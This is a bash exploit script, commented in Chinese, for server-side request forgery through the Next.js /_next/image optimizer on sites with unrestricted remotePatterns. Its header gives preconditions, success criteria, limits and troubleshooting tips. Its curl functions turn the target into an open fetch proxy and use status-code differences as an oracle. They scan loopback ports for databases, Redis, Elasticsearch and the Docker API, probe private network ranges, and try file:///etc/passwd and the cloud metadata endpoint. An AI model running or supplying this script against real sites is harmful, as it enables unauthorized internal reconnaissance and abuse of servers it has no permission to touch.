#!/usr/bin/env bash
# =============================================================================
# Next.js /_next/image 图片优化接口未收紧 remotePatterns → 开放式 SSRF（代取任意外部 URL）
# 且上游状态码逐字透传 → 稳定可用的内网端口存活 oracle
# =============================================================================
# 前置
#   1) 目标是 Next.js 站点且 /_next/image 对外可达（App Router / Pages Router 均可）
#   2) next.config 的 images.remotePatterns / domains 未收紧到具体业务域名
#   3) 零凭据（匿名）
#
# 判据
#   a) 任意外部图片 URL 返回 200 + 真实 image/* 字节（PNG/JPEG 魔数），且响应体积与源站实物一致；
#      对照：非图片响应一律被 optimizer 丢弃为固定文案
#   b) 上游状态码逐字透传：httpbin/status/404 → 404、/status/418 → 418、/status/500 → 500
#      （body 被固定替换为 "\"url\" parameter is valid but upstream response is invalid"，len≈57）
#   c) 端口二分：127.0.0.1:<open-but-non-image> → 404/401（0.5s 即时），
#      127.0.0.1:<closed> → 500 "Internal Server Error"（连接被拒）
#   d) 网段对照：RFC1918 地址 11s 超时 + 500（被丢包），与 127.0.0.1 即时响应形成清晰二分
#   e) 协议白名单：file:///etc/passwd → 400 "\"url\" parameter is invalid"（只允许 http/https）
#
# 能力边界（不要夸大）
#   * 只能外带 image/*：非图片响应体被 optimizer 丢弃 → 这是「盲 SSRF / 端口 oracle 级」，不是任意文件读
#   * 云元数据（169.254.169.254 IMDS）链路可达但响应非 image/* → 拿不到 body
#   * 相对路径 / 0.0.0.0 / [::1] / 十进制 IP 可解析但被 content-type 校验拦
#
# 常见失败原因
#   * 任意外部 URL 返回 400 "url parameter is not allowed" -> remotePatterns 已收紧，本条不成立
#   * 目标对 127.0.0.1:3000 与关闭端口返回同一状态码/同一耗时 -> 无二分，判死
#   * 全部请求超时 -> 走了本机代理，必须 --noproxy '*'
#   * 上游返回 HTML 但拿到 200 -> 是被 CDN/边缘缓存了，换唯一 query 参数（&_=rand）重试
# =============================================================================
set -u
T="${T:-https://<target>}"
C="curl -sk --noproxy '*' -m 20"
IMG(){ $C -o "/tmp/noi_$1.bin" -D "/tmp/noi_$1.hdr" -w "%-40s HTTP %{http_code} size=%{size_download} time=%{time_total}\n" \
        -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36' \
        "$T/_next/image?url=$2&w=64&q=75"; }

echo "== [1] 开放代理判据：任意外部主机代取 =="
IMG ext_png  'https%3A%2F%2Fhttpbin.org%2Fimage%2Fpng'   ; head -c 4 /tmp/noi_ext_png.bin | xxd | head -1
IMG ext_jpg  'https%3A%2F%2Fpicsum.photos%2F64'
IMG ext_ico  'https%3A%2F%2Fgithub.com%2Ffavicon.ico'

echo "== [2] 状态码透传校准 =="
for s in 400 401 403 404 418 500; do IMG "st_$s" "https%3A%2F%2Fhttpbin.org%2Fstatus%2F$s"; done

echo "== [3] 内网端口二分（改 HOST/PORT 复用） =="
HOSTPORT="${HOSTPORT:-127.0.0.1:3000}"
IMG in_open  "http%3A%2F%2F${HOSTPORT}%2Fx.png"
IMG in_path  "http%3A%2F%2F${HOSTPORT}%2Fapi%2Forders"
for p in 80 443 3001 3306 5432 6379 8080 9200 2375 27017; do
  IMG "p_$p" "http%3A%2F%2F127.0.0.1%3A${p}%2Fx.png"
done

echo "== [4] 网段对照（区分本机回环与横向内网） =="
for ip in 10.0.0.1 172.17.0.1 192.168.0.1; do IMG "net_$ip" "http%3A%2F%2F${ip}%2Fx.png"; done

echo "== [5] 协议与形态限制 =="
IMG file   'file%3A%2F%2F%2Fetc%2Fpasswd'
IMG meta   'http%3A%2F%2F169.254.169.254%2Fmetadata%2Finstance%3Fapi-version%3D2021-02-01'